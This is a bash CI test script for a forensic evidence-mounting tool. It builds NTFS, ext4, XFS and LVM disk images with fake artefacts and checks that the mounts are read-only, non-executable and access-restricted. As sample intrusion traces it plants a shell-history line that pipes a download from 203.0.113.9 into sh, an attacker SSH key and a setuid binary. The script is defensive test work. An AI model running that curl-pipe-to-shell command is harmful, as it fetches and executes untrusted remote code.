#!/usr/bin/env bash
# shellcheck disable=SC2016,SC2329  # checks are eval'd strings; cleanup runs from the EXIT trap
# CI check for deploy/forensics/mount-evidence.sh on a throwaway runner:
# build small NTFS, ext4, XFS and ext4-on-LVM images with fake artefacts
# (public sample logs, no real data), mount each the way a forensic host
# would, and prove it is read-only, group-restricted and parseable.
set -euo pipefail
cd "$(dirname "$0")/../.."
[ "$(id -u)" -eq 0 ] || { echo "run with sudo" >&2; exit 1; }
if [ -z "${SKIP_APT:-}" ]; then
  apt-get -qq update && apt-get -qq install -y ntfs-3g bindfs xfsprogs lvm2 e2fsprogs >/dev/null
fi
# sudo drops Go from PATH: the workflow passes the module dirs in.
: "${EVTX_DIR:?set EVTX_DIR}" "${HIVE_DIR:?set HIVE_DIR}"

id agent-ro >/dev/null 2>&1 || useradd --system --no-create-home --home-dir / --shell /bin/sh agent-ro
id agent-sftp >/dev/null 2>&1 || useradd --system --no-create-home --home-dir / --shell /bin/sh agent-sftp

WORK=$(mktemp -d)
fail=0
check() { if eval "$2"; then echo "ok   $1"; else echo "FAIL $1"; fail=1; fi; }
newloop() {  # newloop NAME SIZE -> loop device
  truncate -s "$2" "$WORK/$1.img"
  local l; l=$(losetup --find --show "$WORK/$1.img")
  blockdev --setrw "$l"   # a reused loop device can keep the flag from an earlier run
  echo "$l"
}
cleanup() {
  for m in /forensics/ci-case/*; do mountpoint -q "$m" 2>/dev/null && umount "$m"; done
  for m in /var/lib/ssh-mcp-evidence/ci-case/*; do mountpoint -q "$m" 2>/dev/null && umount "$m"; done
  vgchange -an evvg >/dev/null 2>&1 || true
  # newloop runs in a subshell, so find the loops by their backing files.
  for l in $(losetup -a | grep -F "$WORK/" | cut -d: -f1); do blockdev --setrw "$l" 2>/dev/null || true; losetup -d "$l" 2>/dev/null || true; done
}
trap cleanup EXIT
M() { echo "/forensics/ci-case/$1"; }
# Mount options from /proc/mounts as ",a,b,". No pipes into grep -q: with
# pipefail, grep exiting at the first match can fail the writer (SIGPIPE).
opts() { printf ',%s,' "$(awk -v p="$1" '$2==p{o=$4} END{print o}' /proc/mounts)"; }
has() { [[ "$(opts "$1")" == *",$2,"* ]]; }
ME() { bash deploy/forensics/mount-evidence.sh "$@"; }

# A Linux system tree: secrets, an investigation's targets and an absolute symlink.
linux_tree() {
  local t=$1
  mkdir -p "$t/etc/ssh" "$t/var/log" "$t/root/.ssh" "$t/home/u" "$t/usr/bin"
  echo 'root:x:0:0:root:/root:/bin/bash' > "$t/etc/passwd"
  echo 'root:$6$fake$fakehash:20000::::::' > "$t/etc/shadow"; chmod 0640 "$t/etc/shadow"
  echo 'fake key' > "$t/etc/ssh/ssh_host_ed25519_key"; chmod 0600 "$t/etc/ssh/ssh_host_ed25519_key"
  echo 'Dec 24 10:00:01 host sshd[1]: Accepted publickey for u from 203.0.113.9' > "$t/var/log/auth.log"; chmod 0640 "$t/var/log/auth.log"
  echo 'ssh-ed25519 AAAAfake attacker@example' > "$t/root/.ssh/authorized_keys"; chmod 0600 "$t/root/.ssh/authorized_keys"
  echo 'curl http://203.0.113.9/x | sh' > "$t/home/u/.bash_history"; chown -R 1000:1000 "$t/home/u"; chmod 0600 "$t/home/u/.bash_history"
  printf '#!/bin/sh\necho planted\n' > "$t/usr/bin/planted"; chmod 4755 "$t/usr/bin/planted"
  ln -s /etc/hostname "$t/etc/abs-link"
}
linux_checks() {  # linux_checks LABEL DEVICE
  local lab=$1 m; m=$(M "$lab")
  check "$1: mounted read-only"                 'has "$m" ro'
  check "$1: kernel mount is read-only too"     'has /var/lib/ssh-mcp-evidence/ci-case/$lab ro'
  check "$1: root cannot write"                 '! touch "$m/x" 2>/dev/null'
  check "$1: root cannot delete"                '! rm -f "$m/var/log/auth.log" 2>/dev/null && [ -f "$m/var/log/auth.log" ]'
  check "$1: agent-ro reads a 0600 root file"   'sudo -u agent-ro grep -q attacker "$m/root/.ssh/authorized_keys"'
  check "$1: agent-ro reads auth.log"           'sudo -u agent-ro grep -q 203.0.113.9 "$m/var/log/auth.log"'
  check "$1: original owner kept"               '[ "$(stat -c %u "$m/home/u/.bash_history")" = 1000 ]'
  check "$1: others cannot enter the case"      '! sudo -u nobody ls "$m" >/dev/null 2>&1'
  check "$1: raw mount is root-only"            '! sudo -u agent-ro ls /var/lib/ssh-mcp-evidence/ci-case >/dev/null 2>&1'
  check "$1: nothing executes"                  '! "$m/usr/bin/planted" 2>/dev/null'
  check "$1: setuid ignored"                    'has "$m" nosuid'
  check "$1: absolute symlink kept as a link"   '[ "$(readlink "$m/etc/abs-link")" = /etc/hostname ]'
}

# ---- NTFS (Windows system volume)
L=$(newloop ntfs 64M)
mkntfs -Q -F -L ci "$L" >/dev/null 2>&1
mkdir -p "$WORK/rw" && ntfs-3g "$L" "$WORK/rw"
mkdir -p "$WORK/rw/Windows/System32/config" "$WORK/rw/Windows/System32/winevt/Logs" "$WORK/rw/inetpub/logs/LogFiles/W3SVC1" \
  "$WORK/rw/Users/Administrator/AppData/Local/Google/Chrome/User Data/Default"
cp "$EVTX_DIR/testdata/Security.evtx" "$WORK/rw/Windows/System32/winevt/Logs/Security.evtx"
cp "$HIVE_DIR/testdata/NTUSER.DAT" "$WORK/rw/Users/Administrator/NTUSER.DAT"
echo "fake hive" > "$WORK/rw/Windows/System32/config/SAM"
echo "fake" > "$WORK/rw/Users/Administrator/AppData/Local/Google/Chrome/User Data/Default/Login Data"
echo "2026-12-09 10:33:29 10.0.0.1 GET /x - 80 - 203.0.113.9 - 200 0 0 1" > "$WORK/rw/inetpub/logs/LogFiles/W3SVC1/u_ex261209.log"
umount "$WORK/rw"

ME --case ci-case --label c --device "$L" --hash
m=$(M c)
check "ntfs: kernel read-only on the device"   '[ "$(blockdev --getro "$L")" = 1 ]'
check "ntfs: mounted read-only"                'has "$m" ro'
check "ntfs: root cannot write"                '! touch "$m/inetpub/x" 2>/dev/null'
check "ntfs: root cannot delete"               '! rm -f "$m/inetpub/logs/LogFiles/W3SVC1/u_ex261209.log" 2>/dev/null && [ -f "$m/inetpub/logs/LogFiles/W3SVC1/u_ex261209.log" ]'
check "ntfs: agent-ro can read evidence"       'sudo -u agent-ro head -c 4 "$m/Windows/System32/winevt/Logs/Security.evtx" | grep -q ElfF'
check "ntfs: others cannot read evidence"      '! sudo -u nobody cat "$m/inetpub/logs/LogFiles/W3SVC1/u_ex261209.log" >/dev/null 2>&1'
check "ntfs: no exec on evidence"              'has "$m" noexec'
check "ntfs: streams hidden"                   '! ls "$m/inetpub" | grep -q ":"'
check "custody log has the hash"               'grep -q "sha256 $L [0-9a-f]\{64\}" /forensics/ci-case/custody.log'
check "forensic floor allows /forensics/ only" 'grep -q "\"allow\": \[\"/forensics/\"\]" /etc/ssh-mcp/helper-policy.json'
check "parser reads the event log"             'sudo -u agent-ro ssh-mcp-forensic evtx -id 4624 -limit 3 "$m/Windows/System32/winevt/Logs/Security.evtx" 2>/dev/null | grep -q "\"id\":4624"'
check "parser reads the user hive"             'sudo -u agent-ro ssh-mcp-forensic preset user "$m/Users/Administrator/NTUSER.DAT" | grep -q "CurrentVersion\\\\\\\\Run"'
check "second mount refused"                   '! ME --case ci-case --label c --device "$L" 2>/dev/null'
check "bad case name refused"                  '! ME --case "../etc" --label c --device "$L" 2>/dev/null'
ME --case ci-case --label c --unmount
check "ntfs: unmounted"                        '! mountpoint -q "$m"'

# ---- ext4 (Linux root), populated at mkfs time
linux_tree "$WORK/ext4tree"
L=$(newloop ext4 64M)
mkfs.ext4 -q -F -d "$WORK/ext4tree" "$L"
ME --case ci-case --label root --device "$L"
linux_checks root "$L"
ME --case ci-case --label root --unmount
check "ext4: unmounted, raw mount gone"        '! mountpoint -q "$(M root)" && ! mountpoint -q /var/lib/ssh-mcp-evidence/ci-case/root'

# ---- XFS (Amazon Linux / RHEL root); XFS needs at least 300 MB
L=$(newloop xfs 320M)
mkfs.xfs -q -f "$L"
mkdir -p "$WORK/xrw" && mount "$L" "$WORK/xrw" && linux_tree "$WORK/xrw" && umount "$WORK/xrw"
ME --case ci-case --label xroot --device "$L"
linux_checks xroot "$L"
check "xfs: mounted without log recovery"     'has /var/lib/ssh-mcp-evidence/ci-case/xroot norecovery'
ME --case ci-case --label xroot --unmount

# ---- ext4 on LVM (a partitioned disk with a volume group)
L=$(newloop lvm 256M)
pvcreate -q "$L" >/dev/null && vgcreate -q evvg "$L" >/dev/null && lvcreate -q -y -Zn -Wn -L 120M -n root evvg >/dev/null
lvcreate -q -y -Zn -Wn -L 40M -n swap evvg >/dev/null
mkfs.ext4 -q -F -d "$WORK/ext4tree" /dev/evvg/root
vgchange -an evvg >/dev/null
ME --case ci-case --label lv --device "$L"
linux_checks lv "$L"
check "lvm: logical volume is read-only"       '[ "$(blockdev --getro "$(readlink -f /dev/evvg/root)")" = 1 ]'
check "lvm: custody log records the group"     'grep -q "activated volume group evvg read-only" /forensics/ci-case/custody.log'
ME --case ci-case --label lv --unmount
check "lvm: volume group deactivated"          '[ ! -e /dev/evvg/root ]'

exit $fail
